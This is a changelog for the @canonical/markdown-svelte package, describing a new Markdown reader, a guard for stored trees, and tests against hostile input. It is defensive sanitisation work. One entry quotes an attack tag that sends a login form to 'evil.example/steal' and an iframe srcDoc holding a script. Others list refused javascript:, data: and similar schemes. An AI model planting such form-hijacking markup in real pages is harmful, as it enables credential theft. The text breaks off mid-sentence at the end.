# Change Log

All notable changes to this project will be documented in this file.
See [Conventional Commits](https://conventionalcommits.org) for commit guidelines.

# [0.54.0](https://github.com/canonical/pragma-web/compare/v0.53.0...v0.54.0) (2026-12-22)

**Note:** Version bump only for package @canonical/markdown-svelte





# [0.53.0](https://github.com/canonical/pragma-web/compare/v0.53.0-experimental.0...v0.53.0) (2026-12-20)

**Note:** Version bump only for package @canonical/markdown-svelte





# [0.53.0-experimental.0](https://github.com/canonical/pragma-web/compare/v0.52.0...v0.53.0-experimental.0) (2026-12-20)

**Note:** Version bump only for package @canonical/markdown-svelte





# [0.52.0](https://github.com/canonical/pragma-web/compare/v0.51.0...v0.52.0) (2026-12-17)

### Bug Fixes

* **react-ds-global:** keep Announcement content neutral and flow-safe ([#1747](https://github.com/canonical/pragma-web/issues/1747)) ([ed1f04c](https://github.com/canonical/pragma-web/commit/ed1f04c6b59f3dcd9332eeaf32615708bc8bf04c))


# [0.51.0](https://github.com/canonical/pragma-web/compare/v0.50.0...v0.51.0) (2026-12-06)

### Features

* **markdown-svelte:** adds an experimental Svelte drawer for Markdown and stored trees ([#1875](https://github.com/canonical/pragma-web/issues/1875))

### BREAKING CHANGES

* **markdown-svelte:** @canonical/react-markdown is now @canonical/markdown-react.
  readMarkdown, extractHeadings, remarkPreset and rehypePreset, and the Heading,
  HeadingDepth, MarkdownTreeData, MarkdownError, ReadMarkdownOptions and
  ReadMarkdownResult types, are imported from @canonical/markdown-core.

  * refactor(markdown-core): reads without a Markdown serialiser or a unified processor

  remark-gfm registers the extensions a Markdown serialiser needs to write
  GitHub-flavoured Markdown as well as the ones that read it, which pulled
  mdast-util-to-markdown and markdown-table into every bundle that reads. The
  GFM preset now registers only the reading halves, micromark-extension-gfm and
  gfmFromMarkdown.

  readMarkdown and extractHeadings now attach the same presets without a
  unified processor and call the parser and the HTML conversion directly, so
  unified, vfile and their helpers leave the reading bundle. The presets are
  still unified plugins, and the MDX preset runs them through unified as before.

  Output is byte-identical on every test document. Minified and gzipped,
  reading alone goes from 145.4 KB (43.6 KB) to 117.9 KB (35.2 KB), and
  Markdown from 175.9 KB (54.0 KB) to 150.4 KB (46.2 KB).

  * feat(markdown-core): reads tags a components map allows, falling back to plain Markdown

  A text may now use tags, <Callout title="Note">, when the reader is given
* **markdown-svelte:** aligned table cells render align="…" instead of
  style="text-align:…"; a quote that is not an admonition no longer passes
  other attributes to its <blockquote>, and the default table, code and code
  block no longer forward props other than className and children.

  * fix(ds-app-launchpad): passes a preview heading only its content

  The editor's preview headings spread every prop the Markdown renderer gave
  them onto the heading element. Each heading override now takes its
  children by name and PreviewHeading renders the tag with its content only,
  so no attribute of the document reaches the heading.

  * test(markdown-core): warms the routines up before measuring their growth

  Under a parallel run the quadratic reference measured as linear once: the
  first, smallest size ran before the engine had compiled the routine, which
  flattened the slope. Each routine now runs once at every size before it is
  measured, and the reference passes when any of three measures shows
  quadratic growth, as the scan passes when any shows linear growth, so load
  cannot tip either verdict.

  * test(markdown-core): gives every drawer the plain documents and guarded trees

  Each drawer copied the expected HTML of the plain Markdown fixtures and of
  the tampered trees from the React tests. The testing entry now carries
  markdownDocuments, the plain fixtures with the HTML every element the
  reader produces is drawn as, and each hostile tree's guarded field, the
  tree guardTree returns for it, so a drawer can check its guard step and
  its drawing step against one source. The core checks the guarded trees and
  the error counts; the React package checks the HTML.

  * docs(markdown-react): states the attribute rules, what a stored tree may hold, and how each guarantee is proved

  Both READMEs now give the tag attribute policy next to the tag example:
  the refused names, the dangerous schemes refused in any value, the URL
  attributes and their allowed protocols, what is kept (icon="mdi:home") and
  what is now an error (title="Data: …"), and that a component decides what
  it does with each prop, one that spreads them being trusted with them.

  The guarantees table is re-read against the code: each row names the test
  that proves it, and two rows are added, that no text or tree can make
  reading or drawing throw, and what a stored tree may contain. The
  contradiction about sanitize={false} on MarkdownTree is gone with the prop;
  Markdown's sanitize is documented as deciding only what becomes of raw
  HTML. Override examples name their props instead of spreading them, and
  the package's own components are said never to spread a document's
  attributes. The core README lists the ./draw and ./testing exports, and
  says protocol-relative URLs are kept, as Markdown links keep them.

  * refactor(markdown-svelte): sets each attribute by name instead of spreading a tree's properties

  An element of a document is now drawn with each attribute Markdown produces
  set by name: id, class, href, title, src, alt, align, type, checked,
  disabled, start, the footnote data attributes, data-admonition,
  aria-describedby and aria-label. Any other property of a tree is not drawn,
  and no bag of properties from a document or a stored tree is spread onto an
  element, by the drawer, through <svelte:element>, or by the default
  elements, which name the props they use.

  Element overrides receive the same attributes as individual props
  (MarkdownElementProps, MarkdownElementAttributes). A tag's attributes are
  open-ended, named by the text, so they are passed into its component's props,
  each a prop of its own. The test component that spreads every prop onto an
  element is kept, labelled as the pattern not to follow, so the hostile corpus
  still proves the guard against it.

  * test(markdown-react): shows the drawer sets only allowed properties on an unguarded element

  toReactNode sets on an HTML element only the properties its tag may carry,
  even for a tree that did not pass the guard; a test now draws one directly,
  which also brings the package back to full branch coverage.

  * refactor(markdown-react)!: compiles MDX with a plugin list of its own

  The MDX preset no longer borrows the reader's unified presets. It runs
  remark-gfm, an admonitions plugin of the package's own and rehype-slug with
  the user-content- prefix, the same steps the reader takes, so compiled pages
  keep their markup and heading ids.

  remark-gfm and rehype-slug are optional peer dependencies, beside vite and
  @mdx-js/rollup: an application that compiles MDX installs them, and one that
  never does installs none of them. The core exports ADMONITION_MARKER, the
  marker both readers recognise.

  * feat(markdown-core)!: reads Markdown with markdown-it and rules of its own

  readMarkdown now parses with markdown-it, for CommonMark, tables and
  double-tilde strikethrough, and builds the tree itself, with GFM task list
  items, footnotes, autolink literals and admonitions written here. Tags keep
  every rule they had: capitalised names from the allow-list, quoted or bare
  attributes checked by findTagAttributeProblem, self-closing and paired,
  nested, Markdown inside, block and inline, a paragraph of tags unwrapped,
  every problem reported with its line and column and the text read again as
  plain Markdown. Raw HTML is removed when sanitising and shown as text
  otherwise, as before.

  The trees match those of the micromark pipeline on all 652 CommonMark
  examples, the corpus, the fixtures and both READMEs but one corpus text,
  which the reference reads as an HTML block and hides and markdown-it shows
  as text; the identity test keeps that pipeline as a development dependency
  to prove it. Autolink literals follow the GFM specification, trail and
  parenthesis rules included. Footnotes are read in linear time.

  No scan runs before parsing: the reader reads every slow family measured in
  about linear time. The limits are maxLength (64 KiB, before parsing) and
  maxDepth (128 levels, as markdown-it's nesting limit and then the tree's
  depth). The scan's limits (maxDelimiterRun, maxEmphasisRuns,
  maxBracketDepth, maxQuoteDepth, maxListDepth, maxTagDepth, maxFootnotes,
  maxSetextHeadings, maxBlockquotes) are gone from MarkdownLimits and
  DEFAULT_LIMITS. remarkPreset and rehypePreset are no longer exported. The
  tree's types are declared by the package (MarkdownRoot, MarkdownElement,
  MarkdownText, MarkdownContent, MarkdownProperties), a subset of hast, and
  MarkdownTreeData is MarkdownRoot.

  The dependencies go from 17 direct and 97 installed to two direct
  (markdown-it and github-slugger) and eight installed.

  * refactor(markdown-react)!: draws the tree types the core declares

  toReactNode takes the core's MarkdownRoot and MarkdownContent, so the
  package no longer depends on @types/hast; it stays a development dependency
  for tests that build hast trees by hand.

  * test(markdown-core): measures reading time and growth for every slow family

  Each family a reviewer, a structured fuzz or the former scan found slow (lazy continuation lines, fence tricks, emphasis and link-label runs, repeated list and task items, hard breaks, table rows, footnotes, CRLF headings, unclosed tags, autolink bait) is read at 64 KiB in bounded time, and its growth from 16 to 128 KiB is measured against a quadratic routine the same measure must tell apart.

  * feat(markdown-core): exports a seeded generator of random Markdown from ./testing

  generateMarkdown strings the markers of every construct the reader knows together at random. The core reads 8,000 such texts, with and without tags, sanitised or not, and checks that none throws and that the guard keeps every tree unchanged.

  * test(markdown-react): counts each class of difference between compiled MDX and Markdown

  Over the 652 CommonMark examples and the corpus, 540 texts draw the same compiled as MDX as read as Markdown, MDX refuses 109, and the other 126 differ because MDX is not Markdown: indentation of four columns (52), raw HTML (56), braces and ESM (10), unsafe URLs and attributes (8). The test names the cause of each difference and keeps the counts.

  * docs(markdown-core): describes the markdown-it reader, its GFM, its limits and its dependencies

  The README states what is read by markdown-it and what by the package (single-tilde strikethrough is not supported), every difference from the previous reader, the two limits and what is measured about time (no scan, no worker build condition), and the dependencies.

  * docs(markdown-react): describes the MDX differences, its optional peers and the time guarantee

  The README lists the four classes of difference between compiled MDX and Markdown with their counts, names remark-gfm and rehype-slug as optional peers of the Vite entry, drops the worker build condition, and states each guarantee with the test that proves it.

  * test(markdown-core): bounds reading time against an ordinary document read now

  Under the root gate's parallel load a 64 KiB family took six seconds where it takes a tenth of one idle. The bound is now two seconds or thirty times an ordinary document's reading time, whichever is longer.

  * test(markdown-core): gives each reading-time test a minute under load

  Reading a family at 64 KiB seven times, with the ordinary document it is bounded against, passed its bound but went past Vitest's five-second default under the root gate.

  * refactor(markdown-svelte): draws through the core's drawing rules and guards every tree alike

  The drawer now takes from @canonical/markdown-core/draw what it used to
  decide itself: each HTML element is drawn with the properties
  ELEMENT_PROPERTIES lists for its tag, still set one by one by name, spelled
  with toAttributeName; tags are told apart with isTagName; whitespace a table
  section cannot hold is left out with filterDrawnChildren. A test checks that
  the attributes the drawer sets are exactly the ones the core lists. The tree
  types are the core's own, so @types/hast is no longer a dependency.

  MarkdownTree no longer takes sanitize: every stored tree is guarded the same
  way. On Markdown, sanitize only decides whether raw HTML is removed or shown
  as text. A table cell's alignment, validated by the core, is the align
  attribute, read by the table's stylesheet, which now matches the React one.
  Admonitions use the Announcement's severity. The package moves to 0.50.0 with
  its siblings.

  The tests now draw the core's shared corpus in full (feature, Markdown,
  prose and hostile documents, and hostile stored trees), and hydrate the
  hostile trees, trees with an element where HTML does not allow it, names
  every object inherits, and 480 texts, Markdown and stored trees from the
  core's seeded generators, each drawn with tag components that name their
  props and with ones that spread every prop, the pattern not to follow.

  * docs(markdown-svelte): documents the guard without sanitize and the stricter tag rules

  The README says MarkdownTree guards every tree alike, with no sanitize prop,
  and that sanitize on Markdown only decides whether raw HTML is removed or
  shown. It lists the tag-attribute rules the reader now applies, what an
  element override receives (the properties the core lists for its element),
  what the browser loads (about 55 KB gzipped for the reader, nothing of it for
  a page that only draws stored trees), the guarantees with what proves them,
  and that a component spreading a text's attributes can make Svelte's
  hydration throw on a srcSet.

  * fix(markdown-core): ends a quote's paragraph at a footnote definition

  A definition on a lazy continuation line after a quote's paragraph was read as part of that paragraph, so the note was never defined. It now ends the paragraph, as GFM does.

  * fix(markdown-core): never reads a link inside a link

  A footnote reference in a link's text drew a link inside the link, and an autolink in a link's text did too, which a browser splits apart and React then re-renders on the client. A footnote reference now follows the outermost link, keeping its note referenced, and an autolink there is drawn as its text.

  * fix(markdown-core): guards placements through ancestors, shared nodes and tree size

  guardTree checked only an element's parent, so a stored link below a link through emphasis or a superscript passed and broke hydration. ELEMENT_EXCLUSIONS now names what may not sit anywhere below an element, a link or a checkbox below a link, and the guard enforces it through every element and tag.

  It also re-walked shared nodes, taking exponential time on a structured-cloned tree whose nodes repeat. A node object met twice is now refused, and the guard draws at most maxNodes nodes, MAX_TREE_NODES by default: four for each character of the longest text read by default, where the densest text measured makes three.

  ./testing exports generateNesting, random trees of every element the reader produces nested in and out of place, which the React drawer hydrates.

  * fix(markdown-core): draws an input of a stored tree only as a disabled checkbox

  A stored input with no properties drew a live text box, and a checked checkbox without disabled drew one a reader could tick, with a React warning on every render. guardTree now drops an input unless it keeps type="checkbox" and disabled, as the reader draws a task item's.

  * fix(markdown-core): removes an unsafe URL rather than emptying it

  Read unsanitised, an unsafe link kept href="", a working link to the page itself, and an unsafe image source was emptied, which React warns about on every render, while a sanitised reading removed the property and the guard emptied it. The reader in both modes and guardTree now remove the property; a link stays an anchor with its text, as a sanitised reading and GitHub draw it.

  * fix(markdown-core): refuses autoFocus and React's warning switches on tags

  autoFocus takes the page's focus, and suppressHydrationWarning and suppressContentEditableWarning tell React to hide a difference it would report, so a text may no longer pass them to a tag's component. The READMEs also name srcSet, value, defaultValue and defaultChecked as attributes that pass, as examples of why a component should not spread its props.

  * feat(markdown-core): takes a components map as the tag list, without entries that have no component

  readMarkdown's tags and guardTree's tagNames now also take a drawer's components map. An entry whose value is undefined or null names no tag: reading reports it as an unknown tag and the guard refuses it, so every drawer treats such an entry alike.

  * fix(markdown-react): refuses a tag whose components entry is undefined

  Markdown and MarkdownTree pass the components map itself to the core, so a tag whose entry is undefined is an unknown tag when read and dropped when drawn, rather than drawn as a bare element.

  * refactor(markdown-core)!: lists the headings of a tree rather than of a text

  extractHeadings read its text again with no tags and the default limits, so it could not list the headings of a text read with other options. It now takes the tree readMarkdown returned, follows whatever options the text was read with, needs no parser, and is exported from ./draw as well, for a stored tree.
* **markdown-svelte:** extractHeadings takes a tree instead of a text: call extractHeadings(readMarkdown(source, options).tree).

  * feat(markdown-core): prefixes every id of a reading with an id prefix

  Every text read with the default ids drew the same footnotes heading id, and the same footnote and heading ids, so two texts on one page collided. readMarkdown's idPrefix option starts every id it writes, and every reference to one, with a prefix of the caller's, and guardTree's idPrefix keeps only ids that start with it. Both default to none, which reads today's ids.

  * feat(markdown-react): passes an id prefix to the reader and the guard

  Markdown and MarkdownTree take an idPrefix prop, so two documents on one page can draw ids that never collide.

  * fix(react-ds-app-launchpad): keeps the preview's footnotes heading for screen readers

  The preview's h2 override drew the hidden Footnotes heading as a visible h3 without its id, so the footnotes named nothing. It now draws that heading as the reader does, and each preview prefixes its ids with its own useId, so two previews share none.

  * fix(markdown-core): reads quotes, tables, definitions, raw HTML, fence info and autolinks as the specifications say

  A differential run against the previous reader and GitHub's cmark-gfm found these, each now read as CommonMark 0.31.2 or GFM says:

  - a line indented as code is not a quote's continuation, even when it starts with >;
  - a table's header line may not open a quote or a list item, and its delimiter row holds a pipe;
  - an empty list item does not end a link reference definition's lines, and a destination ends at its line's end;
  - a last line of spaces with no line ending is kept, so an unclosed fence holds it;
  - raw HTML shown as text keeps an indented opener, and a block left open in a container ends with it;
  - a fence's info string is trimmed of spaces and tabs only, so a no-break space is kept;
  - no URL autolink follows [ or ].

  * fix(markdown-core): ends a definition's lines at a heading's underline

  A lone - under [r]: is a setext underline, so the text is a heading, as CommonMark and GitHub read it, not a definition whose destination is -.

  * feat(markdown-core): lets a caller list extra schemes a Markdown link may use

  readMarkdown, guardTree, Markdown and MarkdownTree take linkSchemes, such as ["ds"], so a link written [Button](ds:Button), as a reference link or as <ds:Button>, keeps its href as written for an a override to draw. Images, other URL attributes, tags and literal autolinks never take them. A name that is not a scheme's, or a scheme that can run code (javascript, vbscript, data, blob, file), throws a TypeError. With none listed, nothing changes.

  * fix(markdown-core): ends a link destination at whitespace, even after a backslash

  markdown-it let a backslash carry a destination over a tab, so [p]:\ followed by a tab and > was read as a definition. A destination now ends at a space, tab, control character or line ending unless it is in angle brackets, where an escaped > still continues it. Line endings are also normalised before parsing, so a lone carriage return reads as a line feed throughout.

  * test(markdown-core): names every class of difference from the previous reader

  A structured generator nests every block and inline construct in every container, with tabs, CRLF and Unicode, and every text read differently from the previous reader is shortened to its smallest form and must match a named class, each saying which reading follows CommonMark or GFM. The reference reader moves to a module the identity test shares.

  * docs(markdown-core): lists every class of difference from the previous reader

  The core README's table of differences now names every class the differential test finds, each with which reading follows CommonMark or GFM, and no longer says one CommonMark example differs: none does. The root README no longer says the package holds shared presets.

  * test(markdown-react): names each difference between MDX and Markdown by what differs in the drawings

  The parity test named a difference by the first pattern its text contained. It now draws each text three ways, through Markdown, as plain Markdown compiled by MDX on micromark, and as MDX, and names the cause where the drawings differ: the reading between the first two, the MDX language between the last two. The README's table lists every cause with its count, single tildes and the parser differences included.

  * feat(markdown-core): writes the corpus's expected HTML canonically, with drawCorpusHtml

  The corpus's expected HTML was written as React's server renderer writes it, an image preload and self-closed void elements included, so every other drawer had to normalise React's quirks. ./testing now exports drawCorpusHtml, which writes a guarded tree as canonical HTML, and every expected HTML of the corpus is its output, checked by a test.

  * test(markdown-react): compares drawn markup with the corpus's canonical HTML once both are parsed

  * refactor(markdown-core): reads tokens and lists with .at() where it costs no time

  The reader read markdown-it's tokens by index with a cast. It now reads them with .at() through readToken, which throws on a token markdown-it did not give, and the locator, the heading walks and the footnotes do the same. Reading 64 KiB families takes no longer, measured side by side. The autolink scans keep indexed reads of their typed arrays, read once a character, where .at() measured ten to eighty times slower; each says so.

  * docs(markdown-core): gives the bundle sizes measured after this round

  * feat(markdown-svelte): passes idPrefix and linkSchemes and compares with the canonical corpus

  Markdown and MarkdownTree take idPrefix and linkSchemes, as the React
  drawer does, and pass them to readMarkdown and guardTree. The components map
  is given to the reader and the guard as it is: an entry that is undefined or
  null names no tag there, so the drawer's own filtering of empty entries is
  gone.

  The corpus tests compare the drawn markup with the core's canonical HTML
  once both are parsed, dropping only Svelte's hydration comments; the
  workarounds for React's image preloads, its omitted empty src and attribute
  order are deleted. Hydration now also covers a link or a checkbox below a
  link and a node object met twice, and the props are checked to reach the
  reader and the guard, with a dangerous link scheme throwing.

  * docs(markdown-svelte): documents idPrefix, linkSchemes and why not to spread a tag's props

  The README covers idPrefix on both components, links to things of your own
  through linkSchemes with an a override that names its props, extractHeadings
  taking a tree, what the guard now removes, unwraps or refuses (unsafe URLs,
  links and checkboxes inside links, a node met twice, the node budget), the
  refused React-specific tag attributes, and srcSet, value, defaultValue and
  defaultChecked as the reason a component should not spread a tag's props,
  with the hydration throw Svelte adds for a spread srcSet.

  * fix(markdown-core): reads definitions and unclosed links in linear time again

  The quote correction scanned the lines after every line markdown-it tried as a quote, even one that was no quote, running the quote's ending rules on each: many definitions took quadratic time. It now scans only after a line that opens a quote. The destination correction scanned to the end of the line at every (; it now lets markdown-it read the destination first and reads it again, shorter, only when it went past a line ending or an escaped space.

  The reading-time test adds the definition, unclosed-link, angle-destination and escaped-destination families, and the input that makes each correction and rule work hardest.

  * feat(markdown-core): strikes text through with single tildes, as GFM says

  GFM 6.5 strikes text through between one or two tildes, and GitHub does: ~one~ was left as text. A small inline rule records a single tilde as a delimiter markdown-it pairs only with another single one, in linear time; runs of three or more stay text.

  * fix(markdown-core): links no e-mail address whose domain starts with a dot

  GFM 6.9 wants every part of an address's domain to hold a character, so a@.c is no address; it was linked as mailto:a@.c.

  * feat(markdown-core): places a tag of a declared kind as the element of its kind

  A tag's component could draw a link inside a link, or a block in a line of text, and the browser then repaired the markup. readMarkdown, guardTree, Markdown and MarkdownTree take tagKinds, beside the components map: a block tag is placed and filled as a quote is, an inline tag as emphasis, an interactive tag as a link, so it never sits below a link or another interactive tag. One out of place is unwrapped, its content kept. An undeclared tag keeps today's placement, and the READMEs say what it must draw.

  * fix(markdown-core): refuses an id prefix that is not a name

  An id prefix with a space or a quote drew ids a browser reads apart, and an aria-describedby whose first reference named a host element. readMarkdown and guardTree now throw a TypeError unless the prefix starts with a letter and holds only letters, digits, _ and -; every id still holds a hyphen after it, so none can shadow a page global.

  * fix(react-ds-app-launchpad): gives each preview an id prefix the reader accepts

  * feat(markdown-core): guards a stored tree with the limits it was read with, and says when one is met

  MarkdownTree cut a tree read with raised limits short at 262,144 nodes or depth 256, silently. guardTree takes limits, from which maxDepth and maxNodes follow, and calls onLimit with the limit met when it refuses anything for one. Markdown and MarkdownTree take limits; MarkdownTree draws nothing for a tree past them, never a tree cut short, and calls its onLimit.

  * test(markdown-core): says a JSON tree, not any tree, cannot make guarding or drawing throw

  * test(markdown-react): names a removed URL only where Markdown lacks the URL MDX keeps

  The parity test called any difference between two elements of one name an unsafe URL, ids, classes and alignment included. It now names a removed URL only where Markdown's element lacks an href or src that MDX's has; other attribute differences are the parsers'. Single tildes no longer differ.

  * fix(markdown-core): ends a table at a lone tag, and reads no heading or fence as its header

  GFM ends a table where another block begins: a line holding only a tag became a row, and a heading or a fence over a delimiter row became a table's header, its marker a cell. A rule run only while a table's body is read ends it at a lone tag, and the header correction also refuses a heading or a fence; each looks at one line.

  * test(markdown-core): names every difference over 10,680 nested documents, with corrected citations

  The differential test adds a generator of nested documents, every block and inline construct in up to three levels of quotes, list items and footnotes, with tabs, CRLF and Unicode, beside the structured one: 2,123 of 10,680 documents read differently from the previous reader, each named. New classes cover emphasis runs, code spans holding a line ending, checks before a line ending, tight lists at a quote's end, nested empty items and unclosed fences in list items; widened patterns cover partial tabs and indented code after any container. The README's table puts the two differences an author may meet first, and its citations are checked against the specifications: a code span over a lazy line follows CommonMark 4.8 here.

  * docs(markdown-core): names the no-break space after a lone tag as a difference markdown-it makes

  * test(markdown-core): covers undeclared tag kinds and an empty element at the depth limit

  * feat(markdown-svelte): passes tagKinds and limits, and reports a stored tree past its limits

  Markdown and MarkdownTree take tagKinds and limits, as the React drawer
  does, and pass them to readMarkdown and guardTree. A stored tree past its
  limits is not drawn at all: MarkdownTree draws nothing and calls onLimit
  with the limit met, while Markdown keeps drawing a text past its limits as
  written.

  Hydration now covers a declared interactive tag inside a link and inside
  itself, and a declared block tag in a line of a text and of a stored tree;
  the server tests cover onLimit, the fallback of a text past its limits, and
  a block tag taken out of a line.

  * docs(markdown-svelte): documents tagKinds, limits and onLimit

  The README explains declaring what each tag's component draws, the limits a
  stored tree is drawn with and onLimit, the form an idPrefix must take, and
  words the guarantees as the React package does: the server's HTML is kept
  for every element the package draws and every declared tag, and no text or
  JSON tree can make reading or drawing throw.

  * fix(markdown-core): reports tags out of place for their kind, and shared nodes, rather than dropping them silently

  A tag out of place for its declared kind was unwrapped with no error; it is now a reading error with its line and column, and the text is read as plain Markdown, while the guard still unwraps one in a stored tree. A kind that does not exist throws a TypeError. A node object met twice was dropped without a word; guardTree reports it through onLimit as sharedNode, and MarkdownTree then draws nothing, as for the other limits. onLimit is documented as called while rendering: record or log, do not set state.

  * test(markdown-core): measures reading-time growth only on runs without coverage

  Coverage instruments every branch and slows some families more than others under load, which made the growth measure fail once under coverage. vitest's config provides whether --coverage is on, and the growth test is skipped then; the bounded-time checks still run.

  * test(markdown-core): names the last forms outside the classes, and compares carriage returns in text alone

  E-mail domains with an empty part, a table after a list item's table, a partial tab after spaces in a quote and an empty processing instruction now have named classes. The test normalised carriage returns in the reference's JSON, which also changed a literal backslash and r; it now normalises text values only.

  * fix(markdown-core): requires an id prefix to end with a hyphen

  With a prefix that did not end in a hyphen, two documents could draw the same id: prefix x and a heading user content z, or prefix xuser-content- and a heading z. A prefix must now end with -. The README lists the e-mail and list-table differences, and says why a@b-.c stays linked: GFM 6.9 forbids only a last character of - or _.

  * refactor(markdown-core): names each tag kind in errors from a table

  * feat(markdown-svelte): reports a shared node through onLimit and follows the stricter idPrefix

  MarkdownTree's onLimit takes the core's GuardLimit, so a stored tree holding
  the same node twice is reported as sharedNode and not drawn, as a tree past
  its limits is. The README says onLimit is called while rendering and must
  only record or log, that an idPrefix ends with a hyphen, and that a text
  placing a declared tag where its kind may not go reads as plain Markdown,
  while the guard unwraps such a tag in a stored tree; the tests follow.

  * docs(markdown-svelte): lists the Svelte Markdown package with the other packages

  The repository README's package table and the domains page's folder table
  now include @canonical/markdown-svelte, marked experimental in the README.

  * docs(markdown-svelte): marks the package experimental and documents SvelteKit use

  The README now opens with a notice that the package is experimental: its API
  is under review and may change in any release without a breaking-change
  notice until the review is done, one open question being how natural the
  SvelteKit integration should be without making Kit a dependency. Reading and
  guarding come from @canonical/markdown-core, which is not experimental.

  A "With SvelteKit" section shows a tree read in a load function, returned as
  page data and drawn by MarkdownTree, and Kit's link options set by an a
  override or on an ancestor; nothing in the package depends on Kit. Tests
  check that a tree survives devalue, Kit's page-data serialiser, and draws the
  same markup, and that a server render with an id prefix from $props.id()
  hydrates keeping the server's elements and ids.

  ---------
* **markdown-svelte:** guardTree no longer takes sanitize, and MarkdownTree no
  longer takes a sanitize prop: the guard's rules are the same for every
  tree, so the switch had nothing left to change. Markdown keeps sanitize,
  which now only decides whether raw HTML is removed or shown as text.

  * feat(markdown-svelte): adds a Svelte drawer for Markdown trees

  A new package, @canonical/markdown-svelte, draws the tree that
  @canonical/markdown-core reads, in Svelte 5, with the conventions of the
  React drawer. MarkdownTree draws a stored tree with no Markdown parser in its
  module graph, and runs guardTree first, so every tree is treated as
  untrusted; Markdown is readMarkdown followed by MarkdownTree.

  One components map decides the mode: a lower-case key replaces an HTML
  element, with a component or another tag name; a capitalised key is a tag a
  text may use, and its component receives the attributes as written, strings
  or true, and its content as the children snippet. A tag with no component, or
  whose entry is undefined, is dropped. Every decision about what may be drawn
  comes from the core; the drawer only spells the guarded tree for Svelte: HTML
  attribute names on elements, numbers written as text so Svelte sets them as
  attributes, and whitespace left out of table sections. It never uses
  {[@html](https://github.com/html)}.

  defaultComponents draw admonitions as the design system's Announcement, and
  fenced code and tables with the package's own styles. Inline code is a plain
  <code>, as the Svelte design system has no inline-code element, and a table
  cell's alignment is the align attribute, so no value from a tree reaches a
  style.

  * test(markdown-svelte): draws the shared corpus, tampered trees and React's markup alike

  Every feature, prose and hostile document of the corpus in
  @canonical/markdown-core/testing is drawn on the server with the corpus
  components and compared with the corpus's expected HTML, which the React
  drawer produces byte for byte. Both are compared in the spelling the HTML
  standard's serialiser gives them: Svelte's hydration comments are dropped,
  attributes are sorted, and text, void elements and boolean attributes are
  escaped and written one way. Whitespace is kept exactly.

  Tampered trees, sanitised and not, draw nothing that runs: scripts, handlers
  in any case, style, unsafe URLs, shadowing ids and names, children and $$
  props on a tag, and a tree nested 10,000 deep. Every hostile document leaves
  no hazard with the default elements. The default elements are compared with
  the React drawer's markup, captured by a script into a golden file; the
  differences are listed in the test and limited to inline code, cell
  alignment, the Announcement's spacing and React's image preload links.

  * fix(markdown-core): checks every name and value of a tag's attributes

  A tag passed <Button form="login" formAction="https://evil.example/steal">,
  <Iframe srcDoc="<script>…">, is, contentEditable and httpEquiv to its
  component; <Link to="javascript:…"> and <Link url="data:…"> were not
  guarded because the name was not a URL name; only the first candidate of a
  srcSet was checked; and legitimate values were emptied without a word:
  <Icon icon="mdi:home" /> lost its icon.

  A tag's attributes now follow one policy, the same when reading and when
  drawing a stored tree:

  - Refused names: event handlers, style, children, dangerouslySetInnerHTML,
    key, ref, srcDoc, is, form and every form override of a button,
    httpEquiv, contentEditable and the names every object inherits.
  - Any value that starts with javascript:, vbscript:, data:, blob: or file:,
    once stripped of controls and whitespace the way a browser strips a URL,
    is refused whatever the attribute's name.
  - A URL attribute (the HTML URL attributes without icon, with background
    and longdesc, and any name containing href, src, action or base) must hold
    relative URLs or http, https, irc, ircs, mailto or xmpp ones; every
    candidate of a srcSet and every URL of a ping is checked.
  - Nothing is emptied: a refused attribute is an error with its line and
    column, and the text is read as plain Markdown; drawing drops it.

  * test(markdown-svelte): renders on the server and hydrates every mode cleanly

  A global setup renders each case with the components compiled for the server,
  through svelte/server, and a jsdom project hydrates that markup with the
  components compiled for the browser, refusing to recover from a mismatch. The
  page must keep the very elements the server drew, and match what the browser
  draws alone, for plain Markdown, Markdown with an interactive tag that then
  responds to clicks, a tree read ahead of time and stored as JSON, and every
  feature document that reads without errors. A browser whose components differ
  from the server's is noticed.

  Every hostile document, with no tags, the corpus tags and a tag that spreads
  every prop onto an element, sanitised or not, read or stored, leaves no
  script, frame, handler, style, executable URL or shadowing id in the live DOM
  after hydration. A stored tree naming a DOM property such as innerHTML or
  textContent is drawn as an inert attribute. A browser test hydrates served
  markup in real browsers, for CI.

  * feat(markdown-svelte): adds stories for each mode

  Stories for plain Markdown, Markdown with tags (a design-system call-out and
  an interactive counter), the silent fallback to plain Markdown, and a tree
  read ahead of time and drawn by MarkdownTree, in the package's own Storybook,
  as the other Svelte packages publish theirs.

  * docs(markdown-svelte): documents the two modes, the server and the guarantees

  The README covers who may write plain Markdown and Markdown with tags, how
  tags receive their attributes and children, drawing a stored tree, the
  components map, rendering in the server pass and storing the source or the
  tree rather than HTML, reading slow texts under a time limit, what is
  guaranteed and what proves it, the public API, and how the package differs
  from the React one, which has an MDX mode this package does not.

  * test(markdown-core): carries every reviewed input in the shared corpus

  The corpus every drawer renders now holds the inputs the attribute fixes
  answer, with the HTML a drawer must produce: names every object inherits,
  srcDoc, a tag aimed at the host page's form, is, contentEditable,
  httpEquiv, dangerous schemes under names that are not URL names and hidden
  by controls, blob:, file: and vbscript:, an unsafe second srcSet candidate,
  base names and ping lists; and, accepted, an icon name with a colon, values
  with colons, safe srcSet lists and protocol-relative links, with a title
  starting with "Data:" as the refusal it now is.

  A new hostileTrees list carries stored trees that did not come from the
